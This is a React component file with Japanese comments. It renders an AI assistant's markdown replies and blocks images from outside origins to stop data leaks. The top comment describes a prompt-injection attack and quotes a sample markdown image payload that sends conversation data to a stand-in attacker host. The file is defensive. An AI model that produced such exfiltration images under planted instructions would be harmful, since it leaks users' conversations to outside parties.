import type { Components } from 'react-markdown';
import { isAllowedImageSrc } from '../../utils/url';

// アシスタントの返答はモデルの出力であり、添付ファイルや外部データに仕込まれた指示
// （プロンプトインジェクション）で書かされた可能性がある。`![](https://attacker/?d=...)`
// を <img> にすると、表示した瞬間にブラウザが外部へリクエストを送り会話の中身が漏れる。
// そのため画像は同一オリジンのファイル配信（/api/files/...）だけを描画し、それ以外は
// 「読み込まない」テキストとして見せる。URL のスキーム検査（javascript: 等の除去）は
// react-markdown 既定の urlTransform に任せており、ここでは外していない。

export const assistantMarkdownComponents: Components = {
  img({ src, alt }) {
    const source = typeof src === 'string' ? src : undefined;
    if (source && isAllowedImageSrc(source)) {
      return <img src={source} alt={alt ?? ''} loading="lazy" />;
    }
    // リンクにすると、誤クリック 1 回で漏えいが成立してしまう。URL は目視で確認できる
    // よう文字として出すだけにし、開きたい人はコピーして自分で開く。
    return (
      <span className="message__blocked-image" title="外部の画像は自動で読み込みません">
        <span className="message__blocked-image-label">画像（未読み込み）</span>
        {alt ? <span>{alt}</span> : null}
        {source ? <code className="message__blocked-image-url">{source}</code> : null}
      </span>
    );
  },
  a({ href, children }) {
    // 既定の urlTransform は javascript: 等を空文字にする。空の href は「同じページを
    // 新しいタブで開く」リンクになり紛らわしいので、リンクにせず文字だけ残す。
    if (!href) return <span>{children}</span>;
    // 新しいタブで開き、遷移先に window.opener と Referer（会話 URL）を渡さない。
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
};
